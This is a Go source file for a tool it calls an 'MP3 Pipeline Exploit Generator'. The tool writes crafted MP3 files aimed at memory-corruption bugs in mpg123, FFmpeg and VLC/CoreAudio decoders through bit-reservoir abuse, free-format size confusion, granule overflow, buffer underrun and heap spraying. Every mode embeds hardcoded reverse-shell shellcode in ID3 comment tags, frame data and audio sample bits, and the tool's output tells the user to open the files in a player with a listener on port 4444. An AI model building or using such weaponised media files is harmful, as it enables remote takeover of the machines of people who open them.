package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"math/rand"
	"os"
	"os/exec"
	"strings"
)

// pipeline.go — MP3 Pipeline Exploit Generator
//
// Targets the audio decoding pipeline, not just tags:
//
//  1. main_data_begin abuse (mpg123 / FFmpeg):
//     MP3 Layer III uses a "bit reservoir" — main_data_begin tells the decoder
//     to read data from PREVIOUS frames. A large value forces the decoder to
//     read far back in the input buffer, potentially before allocation.
//     Combined with free-format frames, this can cause buffer size mismatches.
//
//  2. Free-format frame size confusion (mpg123):
//     Free-format (bitrate=0) forces the decoder to scan for the next sync word
//     to determine frame size. A crafted stream can make this scan go way too
//     far, or find a "sync word" inside our payload data.
//
//  3. Granule data overflow:
//     MPEG Layer III has two granules per frame. Corrupting the side info to
//     claim a granule needs more data than exists forces the decoder to
//     overread the frame buffer into adjacent heap allocations.
//
//  4. Ring buffer underrun spray (VLC auhal / CoreAudio):
//     Rapidly changing frame sizes + sample rates cause the audio output ring
//     buffer to underrun. The underrun handler may read from uninitialized or
//     freed memory — where our payload bytes could be.
//
//  5. Heap spray via audio buffer allocation:
//     Force many large buffer allocations then free them, leaving payload
//     bytes in the freed heap chunks (use-after-free / dangling pointer).

type id3Frame struct {
	ID   string
	Data []byte
}

func main() {
	mode := flag.String("mode", "", "maindata | freeformat | granule | underrun | heapspray | all")
	input := flag.String("input", "rickymartin.mp3", "Base MP3")
	output := flag.String("output", "poc.mp3", "Output MP3")
	port := flag.Int("port", 4444, "Reverse shell port")
	bitrate := flag.Int("bitrate", 320, "Bitrate for LSB payload")
	flag.Parse()

	if *mode == "" {
		fmt.Println(`Pipeline Exploit Generator — targets decoder pipeline, not tags

Uso: go run pipeline.go -mode <modo> -output out.mp3 [flags]

Modos:
  maindata    — Abuse main_data_begin (bit reservoir) para leer antes del buffer
  freeformat  — Free-format frames para confundir cálculo de tamaño
  granule     — Overflow en granule data del decoder
  underrun    — Ring buffer underrun spray (frame sizes erraticos)
  heapspray   — Heap spray via múltiples allocs/frees de buffers de audio
  all         — Genera todos los exploits

Flags:
  -input      Base MP3 (default: rickymartin.mp3)
  -output     Output MP3 (default: poc.mp3)
  -port       Puerto reverse shell (default: 4444)
  -bitrate    Bitrate para payload LSB (default: 320)`)
		return
	}

	payload := buildReverseShell(uint16(*port))
	fmt.Printf("[*] Shellcode: %d bytes (puerto %d)\n", len(payload), *port)

	data, err := os.ReadFile(*input)
	if err != nil {
		fmt.Printf("Error: %v\n", err)
		return
	}
	audioData := stripID3(data)

	// Generate payload-infused PCM for heap spray
	fmt.Println("[*] Generando payload PCM para heap spray...")
	tmpWav := "/tmp/pipe_lsb_stage.wav"
	runFFmpeg("-i", *input, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)
	embedded := embedLSB(samples, payload)
	writeWAV("/tmp/pipe_lsb.wav", embedded, 44100, 2)
	runFFmpeg("-i", "/tmp/pipe_lsb.wav", "-codec:a", "libmp3lame",
		"-b:a", fmt.Sprintf("%dk", *bitrate), "-ar", "44100", "-ac", "2",
		"/tmp/pipe_payload.mp3", "-y")
	os.Remove(tmpWav)
	os.Remove("/tmp/pipe_lsb.wav")
	payloadedMP3, _ := os.ReadFile("/tmp/pipe_payload.mp3")
	os.Remove("/tmp/pipe_payload.mp3")
	fmt.Printf("[*] Payload MP3: %d bytes\n", len(payloadedMP3))

	modes := strings.Split(*mode, ",")
	for _, m := range modes {
		m = strings.TrimSpace(m)
		out := *output
		if len(modes) > 1 || m == "all" {
			out = fmt.Sprintf("pipe_%s.mp3", m)
		}

		switch m {
		case "maindata":
			generateMainDataAbuse(audioData, payload, payloadedMP3, out)
		case "freeformat":
			generateFreeFormat(audioData, payload, payloadedMP3, out)
		case "granule":
			generateGranuleOverflow(audioData, payload, payloadedMP3, out)
		case "underrun":
			generateUnderrun(audioData, payload, payloadedMP3, out)
		case "heapspray":
			generateHeapSpray(audioData, payload, payloadedMP3, out)
		case "all":
			generateMainDataAbuse(audioData, payload, payloadedMP3, "pipe_maindata.mp3")
			generateFreeFormat(audioData, payload, payloadedMP3, "pipe_freeformat.mp3")
			generateGranuleOverflow(audioData, payload, payloadedMP3, "pipe_granule.mp3")
			generateUnderrun(audioData, payload, payloadedMP3, "pipe_underrun.mp3")
			generateHeapSpray(audioData, payload, payloadedMP3, "pipe_heapspray.mp3")
		default:
			fmt.Printf("Modo desconocido: %s\n", m)
		}
	}

	fmt.Println("\n[+] Listo. Reproducir con: open -a <reproductor> pipe_*.mp3")
	fmt.Println("[*] Listener: ./ID3c --port 4444")
}

// ============================================================
// 1. MAIN_DATA_BEGIN ABUSE
// ============================================================
// Layer III bit reservoir: main_data_begin tells decoder to look
// BACKWARD in the bitstream. A huge value reads from before the
// current buffer allocation → heap overflow read (potential info leak)
// or, if combined with a small buffer, write past the beginning.
//
// mpg123 error: "external buffer of size X, need Y"
// This means we can control how much the decoder reads/writes.

func generateMainDataAbuse(audio, payload, payloadedMP3 []byte, output string) {
	fmt.Println("\n[*] === MAIN_DATA_BEGIN ABUSE ===")

	var buf []byte

	// Valid ID3 tag with payload
	commData := buildCOMMData(string(payload))
	tag := createID3Tag([]id3Frame{{ID: "COMM", Data: commData}})
	buf = append(buf, tag...)

	// Xing header (legit-looking)
	buf = append(buf, []byte("Xing")...)
	buf = append(buf, 0x00, 0x00, 0x00, 0x07) // flags: frames + bytes
	buf = append(buf, make([]byte, 8)...)      // frame/byte counts
	buf = append(buf, make([]byte, 100)...)    // TOC
	buf = append(buf, 0x00, 0x00)             // scale

	// Phase 1: Inject payload MP3 data interleaved with craft
	// First, put some payload data in the stream
	buf = append(buf, payloadedMP3[len(tag):imin(len(payloadedMP3), len(tag)+4096)]...)

	// Phase 2: Crafted frames with extreme main_data_begin values
	// In MPEG1 Layer III JS, side_info is 17 bytes (no CRC):
	//   bytes 0-1: main_data_begin (back-reference in bytes)
	//   byte 2-5: gr0 ch0/ch1 private/scfsi/block_type
	//   byte 6-11: gr1 ch0/ch1
	//   byte 12-16: more gr1 data
	//
	// Setting main_data_begin to a huge value forces the decoder
	// to seek far back in its internal buffer.

	for i := 0; i < 200; i++ {
		// MPEG1 Layer III frame header
		header := []byte{0xFF, 0xFB, 0x90, 0x00} // 128kbps, 44100Hz, JS

		// Side info with huge main_data_begin
		sideInfo := make([]byte, 17)

		// main_data_begin: encode large back-reference
		// Maximum that fits in 9 bits: 511 (bytes back)
		// Some decoders handle this differently — some use it as
		// offset into the internal bit reservoir buffer
		switch i % 5 {
		case 0:
			// Maximum back-reference (511 bytes)
			sideInfo[0] = 0xFF // 9 bits: 1_1111_1111 = 511
			sideInfo[1] = 0x03
		case 1:
			// Zero back-reference (normal)
			sideInfo[0] = 0x00
			sideInfo[1] = 0x00
		case 2:
			// Moderate (256)
			sideInfo[0] = 0x80
			sideInfo[1] = 0x02
		case 3:
			// Max again
			sideInfo[0] = 0xFF
			sideInfo[1] = 0x03
		case 4:
			// Zero
			sideInfo[0] = 0x00
			sideInfo[1] = 0x00
		}

		// Set block_type=2 (short windows) for granule 0, channel 0
		// This reduces the expected data size, making the decoder
		// think the frame needs less data than we provide
		sideInfo[6] = 0x12 // block_switch=1, block_type=2
		sideInfo[12] = 0x12

		// Build frame
		var frame []byte
		frame = append(frame, header...)
		frame = append(frame, sideInfo...)

		// Fill main_data with payload bytes
		mainData := make([]byte, 1440) // typical for 128kbps
		for j := range mainData {
			mainData[j] = payload[(i*17+j)%len(payload)]
		}
		frame = append(frame, mainData...)

		buf = append(buf, frame...)
	}

	// Phase 3: Append remaining payloaded audio (with shellcode in LSBs)
	buf = append(buf, payloadedMP3...)

	os.WriteFile(output, buf, 0644)
	fmt.Printf("[+] %s — %d bytes\n", output, len(buf))
	fmt.Println("    Ataque: main_data_begin alternando 0↔511 forzando read-ahead/behind")
	fmt.Println("    Target: mpg123 external buffer mismatch (code 6/11)")
}

// ============================================================
// 2. FREE-FORMAT CONFUSION
// ============================================================
// Bitrate index 0 = "free format". The decoder must scan forward
// to find the next sync word (0xFF 0xE0+) to determine frame size.
// If we place fake sync words at strategic offsets inside our
// payload data, the decoder allocates a frame buffer of that
// (payload-controlled) size and copies our data into it.

func generateFreeFormat(audio, payload, payloadedMP3 []byte, output string) {
	fmt.Println("\n[*] === FREE-FORMAT CONFUSION ===")

	var buf []byte

	commData := buildCOMMData(string(payload))
	tag := createID3Tag([]id3Frame{{ID: "COMM", Data: commData}})
	buf = append(buf, tag...)

	// No Xing header — free-format and Xing don't mix well

	// Phase 1: Build a frame where the "size" is determined by
	// where we place the next sync word.
	//
	// Frame header: MPEG1 Layer III, free-format (bitrate=0), 44100, JS
	header := []byte{0xFF, 0xFB, 0x00, 0xC0}

	// Side info
	sideInfo := make([]byte, 17)
	sideInfo[0] = 0x00 // main_data_begin = 0
	sideInfo[6] = 0x12 // block_type=2 for gr0 ch0
	sideInfo[12] = 0x12

	buf = append(buf, header...)
	buf = append(buf, sideInfo...)

	// Now fill with payload data, placing fake sync words at
	// strategic intervals to control how the decoder sizes this frame
	//
	// We want the frame to be LARGE so the decoder allocates a big buffer
	// and copies lots of our payload data into it.

	// Fill 64KB of "frame data" with payload repeated
	frameSize := 65536
	frameData := make([]byte, frameSize)
	for i := range frameData {
		frameData[i] = payload[i%len(payload)]
	}

	// Place NO sync words in the data (avoid 0xFF 0xEx patterns)
	// Replace any accidental sync patterns
	for i := 0; i < len(frameData)-1; i++ {
		if frameData[i] == 0xFF && (frameData[i+1]&0xE0) == 0xE0 {
			frameData[i+1] = frameData[i+1] & 0x1F // break sync
		}
	}

	buf = append(buf, frameData...)

	// Place the "next" sync word at exactly our desired frame size
	// This tells the free-format scanner: "this frame is 65536 bytes"
	nextSync := []byte{0xFF, 0xFB, 0x90, 0x00} // normal 128kbps frame
	buf = append(buf, nextSync...)

	// Normal frames after (from original audio, with payload)
	buf = append(buf, payloadedMP3[len(tag):]...)

	os.WriteFile(output, buf, 0644)
	fmt.Printf("[+] %s — %d bytes\n", output, len(buf))
	fmt.Println("    Ataque: Free-format frame de 64KB con payload, sin sync words internos")
	fmt.Println("    Target: mpg123 \"Cannot look for freeformat frame size\"")
	fmt.Println("    El decoder escanea buscando el siguiente sync → lee 64KB de payload")
}

// ============================================================
// 3. GRANULE DATA OVERFLOW
// ============================================================
// In Layer III, each frame has 2 granules. The side info tells
// the decoder how many bytes of Huffman data each granule needs.
// By lying about this (claiming more data than exists), the
// decoder reads past the frame buffer into adjacent heap.
//
// Additionally: big_values and part2_3_length control how much
// spectral data the decoder decodes. Huge values = huge reads.

func generateGranuleOverflow(audio, payload, payloadedMP3 []byte, output string) {
	fmt.Println("\n[*] === GRANULE DATA OVERFLOW ===")

	var buf []byte

	commData := buildCOMMData(string(payload))
	tag := createID3Tag([]id3Frame{{ID: "COMM", Data: commData}})
	buf = append(buf, tag...)

	// Xing header
	buf = append(buf, []byte("Xing")...)
	buf = append(buf, 0x00, 0x00, 0x00, 0x07)
	buf = append(buf, make([]byte, 108)...)

	// Craft frames with corrupt granule info
	for i := 0; i < 100; i++ {
		// MPEG1 Layer III, 128kbps, 44100, JS, no CRC
		header := []byte{0xFF, 0xFB, 0x90, 0x00}
		sideInfo := make([]byte, 17)

		sideInfo[0] = 0x00 // main_data_begin = 0

		// Granule 0, Channel 0:
		//   bits 0: block_switch (2 bits)
		//   bits 2-3: window_switching (1 bit + block_type 2 bits)
		//   bits 4-5: mix (for block_type=2)
		//
		// Use long blocks (normal) but set huge big_values count
		// big_values encodes the number of frequency lines with
		// Huffman-coded values. Max valid: 576 (9 bits)
		// Some decoders don't properly bounds-check this.

		// Actually, big_values is in the main_data, not side_info.
		// The side_info controls block_type, etc.
		// The main_data (Huffman coded) is where the actual decoding happens.

		// Set block_type = 1 (start block) for gr0 ch0
		// This triggers a specific code path in the decoder
		sideInfo[6] = 0x32 // block_switch=1, mixed_block_flag=0, block_type=1
		sideInfo[12] = 0x32

		// Build frame with payload as main_data
		var frame []byte
		frame = append(frame, header...)
		frame = append(frame, sideInfo...)

		// Main data: payload bytes + some Huffman-like data
		mainData := make([]byte, 800)
		for j := range mainData {
			mainData[j] = payload[(i*31+j)%len(payload)]
		}

		// For frames targeting big_values overflow:
		if i%3 == 0 {
			// Force big_values to maximum by crafting specific bit patterns
			// In the Huffman data, the first few bits encode big_values
			// as part of the side_info/main_data structure
			mainData[0] = 0xFF // maximum big_values pattern
			mainData[1] = 0xC0
		}

		frame = append(frame, mainData...)
		buf = append(buf, frame...)
	}

	// Append payloaded audio
	buf = append(buf, payloadedMP3[len(tag):]...)

	os.WriteFile(output, buf, 0644)
	fmt.Printf("[+] %s — %d bytes\n", output, len(buf))
	fmt.Println("    Ataque: Granules con block_type=1 y datos Huffman corruptos")
	fmt.Println("    Target: Decoder reads past frame buffer parsing granule spectral data")
}

// ============================================================
// 4. RING BUFFER UNDERRUN SPRAY
// ============================================================
// The audio output ring buffer (CoreAudio in VLC's auhal) has
// a fixed size. If the decoder produces frames of wildly varying
// sizes, the ring buffer can underrun (empty) or overflow.
//
// VLC auhal string: "underrun of %zu bytes"
//
// Strategy: Rapidly alternate between tiny and huge frames so
// the output buffer's read/write pointers desynchronize. When
// the underrun handler reads from the buffer, it may read
// uninitialized/freed data that contains our payload.

func generateUnderrun(audio, payload, payloadedMP3 []byte, output string) {
	fmt.Println("\n[*] === RING BUFFER UNDERRUN SPRAY ===")

	var buf []byte

	commData := buildCOMMData(string(payload))
	tag := createID3Tag([]id3Frame{{ID: "COMM", Data: commData}})
	buf = append(buf, tag...)

	rng := rand.New(rand.NewSource(42))

	// Alternate between:
	// - Very small frames (high bitrate, mono → tiny frame size)
	// - Very large frames (low bitrate → huge frame size)
	// - Different sample rates (forces resampling in the output)
	// - Free-format frames (unknown size, scan-based)
	// - Normal frames from payloaded MP3 (containing shellcode in LSBs)

	// Get normal frames from payloaded MP3
	normalFrames := parseMPEGFrames(payloadedMP3)
	fmt.Printf("[*] %d frames normales del payload MP3\n", len(normalFrames))

	for i := 0; i < 500; i++ {
		var frame []byte

		switch i % 8 {
		case 0:
			// Tiny frame: MPEG1 Layer III, 320kbps, 48000Hz, mono
			// Frame size = 144 * 320000 / 48000 = 960 bytes
			frame = []byte{0xFF, 0xF9, 0xE0, 0x00} // 320k, 48kHz, mono
			frame = append(frame, make([]byte, 960-4)...)

		case 1:
			// Huge frame: MPEG2.5 Layer III, 8kbps, 8000Hz, mono
			// Frame size = 144 * 8000 / 8000 = 144 bytes (but we extend it)
			frame = []byte{0xFF, 0xE3, 0x50, 0x00} // 8k, 8kHz, mono
			frame = append(frame, make([]byte, 4096)...)

		case 2:
			// Normal frame with payload from the LSB-infused MP3
			if len(normalFrames) > 0 {
				idx := i % len(normalFrames)
				frame = make([]byte, len(normalFrames[idx]))
				copy(frame, normalFrames[idx])
			} else {
				frame = []byte{0xFF, 0xFB, 0x90, 0x00}
				frame = append(frame, make([]byte, 1440-4)...)
			}

		case 3:
			// Free-format frame (bitrate=0) — decoder must scan
			frame = []byte{0xFF, 0xFB, 0x00, 0xC0}
			// Fill with payload, NO sync words
			freeData := make([]byte, 8192)
			for j := range freeData {
				freeData[j] = payload[(i*7+j)%len(payload)]
			}
			// Remove accidental sync words
			for j := 0; j < len(freeData)-1; j++ {
				if freeData[j] == 0xFF && (freeData[j+1]&0xE0) == 0xE0 {
					freeData[j+1] &= 0x1F
				}
			}
			frame = append(frame, freeData...)

		case 4:
			// MPEG2 Layer III, 8kbps, 11025Hz, mono (very small)
			frame = []byte{0xFF, 0xF3, 0x50, 0x00}
			frame = append(frame, make([]byte, 100)...)

		case 5:
			// Normal payloaded frame
			if len(normalFrames) > 0 {
				idx := (i + 100) % len(normalFrames)
				frame = make([]byte, len(normalFrames[idx]))
				copy(frame, normalFrames[idx])
			}

		case 6:
			// Corrupted frame: valid sync but garbage content
			frame = []byte{0xFF, 0xFB, 0x90, 0x00}
			garbage := make([]byte, 1440)
			rng.Read(garbage)
			frame = append(frame, garbage...)

		case 7:
			// Another free-format with different payload arrangement
			frame = []byte{0xFF, 0xFB, 0x00, 0xC0}
			freeData := make([]byte, 32768) // 32KB free-format
			for j := range freeData {
				freeData[j] = payload[(i*13+j)%len(payload)] ^ byte(rng.Intn(256))
			}
			for j := 0; j < len(freeData)-1; j++ {
				if freeData[j] == 0xFF && (freeData[j+1]&0xE0) == 0xE0 {
					freeData[j+1] &= 0x1F
				}
			}
			frame = append(frame, freeData...)
			// Put a sync word at the end to "close" this free-format frame
			frame = append(frame, 0xFF, 0xFB, 0x90, 0x00)
		}

		buf = append(buf, frame...)
	}

	// End with normal audio
	buf = append(buf, payloadedMP3[len(tag):]...)

	os.WriteFile(output, buf, 0644)
	fmt.Printf("[+] %s — %d bytes\n", output, len(buf))
	fmt.Println("    Ataque: Alternancia 8 patrones (tiny↔huge↔free↔normal↔corrupted)")
	fmt.Println("    Target: auhal ring buffer underrun + free-format scanner confusion")
	fmt.Println("    Los frames free-format de 32KB contienen payload en cada byte")
}

// ============================================================
// 5. HEAP SPRAY VIA AUDIO BUFFERS
// ============================================================
// Allocate many audio buffers, fill them with payload, then let
// the decoder free them. The payload bytes remain in freed heap
// chunks. If a subsequent allocation reuses that chunk without
// zeroing, our payload is in the new buffer.
//
// Strategy: Create an MP3 that forces the decoder to:
// 1. Allocate large buffers (via big frames / high sample rate)
// 2. Write payload data into them
// 3. Free them (via format change / error recovery)
// 4. Re-allocate (next frame triggers new allocation)
// 5. The new allocation may overlap freed payload chunks

func generateHeapSpray(audio, payload, payloadedMP3 []byte, output string) {
	fmt.Println("\n[*] === HEAP SPRAY VIA AUDIO BUFFERS ===")

	var buf []byte

	commData := buildCOMMData(string(payload))
	tag := createID3Tag([]id3Frame{{ID: "COMM", Data: commData}})
	buf = append(buf, tag...)

	// Phase 1: Spray — many large frames full of payload
	// Use 44100Hz stereo normal frames (417 bytes each typically)
	// Each frame's decoded output is 2*1152 = 2304 bytes of PCM
	// That's where our LSB payload will be

	// First, put the LSB-payloaded MP3 data (which contains shellcode in samples)
	buf = append(buf, payloadedMP3[len(tag):]...)

	// Phase 2: Trigger many alloc/free cycles
	// Alternate between different formats to force buffer reallocation
	for cycle := 0; cycle < 20; cycle++ {
		// Burst of normal frames (allocates output buffers)
		for j := 0; j < 50; j++ {
			frame := []byte{0xFF, 0xFB, 0x90, 0x00}
			frame = append(frame, make([]byte, 1400)...)
			buf = append(buf, frame...)
		}

		// Change sample rate (forces decoder to reallocate with new size)
		srFrame := []byte{0xFF, 0xFB, 0x94, 0x00} // 128kbps, 22050Hz
		srFrame = append(srFrame, make([]byte, 2880)...)
		buf = append(buf, srFrame...)

		// Change to mono (halves the buffer size)
		monoFrame := []byte{0xFF, 0xFB, 0x90, 0x00} // 128kbps, 44100Hz, mono
		monoFrame = append(monoFrame, make([]byte, 1440)...)
		buf = append(buf, monoFrame...)

		// Back to stereo
		for j := 0; j < 50; j++ {
			frame := []byte{0xFF, 0xFB, 0x90, 0xC0} // stereo
			frame = append(frame, make([]byte, 1400)...)
			buf = append(buf, frame...)
		}
	}

	// Phase 3: Trigger use-after-free
	// Put a frame that will cause the decoder to read from a
	// recently-freed buffer that may still contain payload
	// This is done by having main_data_begin point backward
	// into what was a previous (now freed) allocation

	for i := 0; i < 10; i++ {
		header := []byte{0xFF, 0xFB, 0x90, 0xC0}
		sideInfo := make([]byte, 17)
		sideInfo[0] = 0xFF // main_data_begin = max (511)
		sideInfo[1] = 0x03
		sideInfo[6] = 0x12 // block_type=2

		frame := append(header, sideInfo...)
		frame = append(frame, make([]byte, 1400)...)

		buf = append(buf, frame...)
	}

	os.WriteFile(output, buf, 0644)
	fmt.Printf("[+] %s — %d bytes\n", output, len(buf))
	fmt.Println("    Ataque: Alloc/free cycles con cambio de formato + main_data_begin backward")
	fmt.Println("    Target: Decoder reutiliza heap freed chunks que contienen payload LSB")
}

// ============================================================
// HELPERS
// ============================================================

func buildCOMMData(text string) []byte {
	data := make([]byte, 0, 1+3+len(text)+20)
	data = append(data, 0x00)
	data = append(data, 'e', 'n', 'g')
	data = append(data, []byte("ID3Test\x00")...)
	data = append(data, []byte(text)...)
	return data
}

func createID3Tag(frames []id3Frame) []byte {
	var body []byte
	for _, fr := range frames {
		if len(fr.ID) != 4 {
			continue
		}
		hdr := make([]byte, 10)
		copy(hdr[0:4], []byte(fr.ID))
		binary.BigEndian.PutUint32(hdr[4:8], uint32(len(fr.Data)))
		body = append(body, hdr...)
		body = append(body, fr.Data...)
	}
	hdr := make([]byte, 10)
	copy(hdr[0:3], "ID3")
	hdr[3] = 3
	sync := encodeSyncsafe(uint32(len(body)))
	copy(hdr[6:10], sync)
	return append(hdr, body...)
}

func encodeSyncsafe(size uint32) []byte {
	b := make([]byte, 4)
	b[0] = byte((size >> 21) & 0x7F)
	b[1] = byte((size >> 14) & 0x7F)
	b[2] = byte((size >> 7) & 0x7F)
	b[3] = byte(size & 0x7F)
	return b
}

func decodeSyncsafe(b []byte) uint32 {
	if len(b) < 4 {
		return 0
	}
	return ((uint32(b[0]) & 0x7f) << 21) |
		((uint32(b[1]) & 0x7f) << 14) |
		((uint32(b[2]) & 0x7f) << 7) |
		(uint32(b[3]) & 0x7f)
}

func stripID3(data []byte) []byte {
	if len(data) < 10 || string(data[:3]) != "ID3" {
		return data
	}
	size := decodeSyncsafe(data[6:10])
	end := 10 + int(size)
	if end > len(data) {
		end = len(data)
	}
	return data[end:]
}

func parseMPEGFrames(data []byte) [][]byte {
	var frames [][]byte
	start := findFirstMPEGFrame(data)
	if start < 0 {
		return frames
	}
	pos := start
	for pos+4 <= len(data) {
		if data[pos] != 0xFF || (data[pos+1]&0xE0) != 0xE0 {
			pos++
			continue
		}
		h := binary.BigEndian.Uint32(data[pos : pos+4])
		version := (h >> 19) & 0x3
		layer := (h >> 17) & 0x3
		brIdx := (h >> 12) & 0xF
		srIdx := (h >> 10) & 0x3
		pad := (h >> 9) & 0x1

		if version == 1 && layer == 0 {
			pos++
			continue
		}

		fs := calcFrameSize(version, layer, brIdx, srIdx, pad)
		if fs <= 0 || pos+fs > len(data) {
			pos++
			continue
		}
		frames = append(frames, data[pos:pos+fs])
		pos += fs
	}
	return frames
}

func calcFrameSize(version, layer, brIdx, srIdx, padding uint32) int {
	var layerIdx uint32
	switch layer {
	case 3:
		layerIdx = 2
	case 2:
		layerIdx = 1
	case 1:
		layerIdx = 0
	default:
		return 0
	}

	brMpeg1 := [3][16]int{
		{0, 32, 40, 48, 56, 64, 80, 96, 112, 128, 160, 192, 224, 256, 320, 0},
		{0, 32, 48, 56, 64, 80, 96, 112, 128, 160, 192, 224, 256, 320, 384, 0},
		{0, 32, 64, 96, 128, 160, 192, 224, 256, 288, 320, 352, 384, 416, 448, 0},
	}
	brMpeg2 := [3][16]int{
		{0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128, 144, 160, 0},
		{0, 8, 16, 24, 32, 40, 48, 56, 64, 80, 96, 112, 128, 144, 160, 0},
		{0, 32, 48, 56, 64, 80, 96, 112, 128, 144, 160, 176, 192, 224, 256, 0},
	}
	srMpeg1 := [4]int{44100, 48000, 32000, 0}
	srMpeg2 := [4]int{22050, 24000, 16000, 0}

	var vIdx uint32
	if version == 3 {
		vIdx = 0
	} else {
		vIdx = 1
	}
	if brIdx == 0 || brIdx == 15 || srIdx == 3 {
		return 0
	}

	var br, sr int
	if vIdx == 0 {
		br = brMpeg1[layerIdx][brIdx]
		sr = srMpeg1[srIdx]
	} else {
		br = brMpeg2[layerIdx][brIdx]
		sr = srMpeg2[srIdx]
	}
	if br == 0 || sr == 0 {
		return 0
	}
	if layerIdx == 2 {
		return (12*br*1000/sr + int(padding)) * 4
	}
	return 144*br*1000/sr + int(padding)
}

func findFirstMPEGFrame(data []byte) int {
	for i := 0; i+4 <= len(data); i++ {
		if data[i] == 0xFF && (data[i+1]&0xE0) == 0xE0 {
			return i
		}
	}
	return -1
}

func wavToSamples(wavData []byte) []int16 {
	idx := findChunk(wavData, "data")
	if idx < 0 {
		return nil
	}
	dataChunk := wavData[idx+8:]
	samples := make([]int16, len(dataChunk)/2)
	for i := 0; i < len(samples); i++ {
		samples[i] = int16(binary.LittleEndian.Uint16(dataChunk[i*2 : i*2+2]))
	}
	return samples
}

func findChunk(data []byte, name string) int {
	pos := 12
	for pos+8 < len(data) {
		if string(data[pos:pos+4]) == name {
			return pos
		}
		size := int(binary.LittleEndian.Uint32(data[pos+4 : pos+8]))
		pos += 8 + size
		if size == 0 {
			break
		}
	}
	return -1
}

func writeWAV(filename string, samples []int16, sampleRate, channels int) {
	dataSize := len(samples) * 2
	wav := make([]byte, 0, 44+dataSize)
	wav = append(wav, []byte("RIFF")...)
	wav = append(wav, make([]byte, 4)...)
	wav = append(wav, []byte("WAVE")...)
	wav = append(wav, []byte("fmt ")...)
	wav = append(wav, 16, 0, 0, 0)
	wav = append(wav, 1, 0)
	wav = append(wav, byte(channels), 0)
	br := make([]byte, 4)
	binary.LittleEndian.PutUint32(br, uint32(sampleRate))
	wav = append(wav, br...)
	binary.LittleEndian.PutUint32(br, uint32(sampleRate*channels*2))
	wav = append(wav, br...)
	wav = append(wav, byte(channels*2), 0)
	wav = append(wav, 16, 0)
	wav = append(wav, []byte("data")...)
	sz := make([]byte, 4)
	binary.LittleEndian.PutUint32(sz, uint32(dataSize))
	wav = append(wav, sz...)
	for _, s := range samples {
		wav = append(wav, byte(s), byte(s>>8))
	}
	binary.LittleEndian.PutUint32(wav[4:8], uint32(len(wav)-8))
	os.WriteFile(filename, wav, 0644)
}

func embedLSB(samples []int16, payload []byte) []int16 {
	out := make([]int16, len(samples))
	copy(out, samples)
	bitIdx := 0
	for _, b := range payload {
		for bit := 7; bit >= 0; bit-- {
			if bitIdx >= len(out) {
				return out
			}
			out[bitIdx] = (out[bitIdx] &^ 1) | int16((b>>uint(bit))&1)
			bitIdx++
		}
	}
	return out
}

func runFFmpeg(args ...string) {
	cmd := exec.Command("ffmpeg", args...)
	var stderr strings.Builder
	cmd.Stderr = &stderr
	cmd.Run()
}

func buildReverseShell(port uint16) []byte {
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)
	var sc []byte
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x61, 0x00, 0x00, 0x02,
		0x48, 0xc7, 0xc7, 0x02, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00,
		0x48, 0x31, 0xd2, 0x0f, 0x05,
		0x48, 0x89, 0xc7, 0x49, 0x89, 0xc5,
		0x48, 0xc7, 0xc0, 0x62, 0x00, 0x00, 0x02,
		0x48, 0x31, 0xf6, 0x56,
		0x66, 0x68, portBE[0], portBE[1],
		0x66, 0x6a, 0x02,
		0x48, 0x89, 0xe6, 0xb2, 0x10, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, 0x4c, 0x89, 0xef, 0x48, 0x31, 0xf6, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, 0x4c, 0x89, 0xef,
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, 0x4c, 0x89, 0xef,
		0x48, 0xc7, 0xc6, 0x02, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x02,
		0xeb, 0x0d, 0xe8, 0xf2, 0xff, 0xff, 0xff,
		0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
		0x5f, 0x48, 0x31, 0xf6, 0x48, 0x31, 0xd2, 0x0f, 0x05,
	)
	return sc
}

func imin(a, b int) int {
	if a < b {
		return a
	}
	return b
}
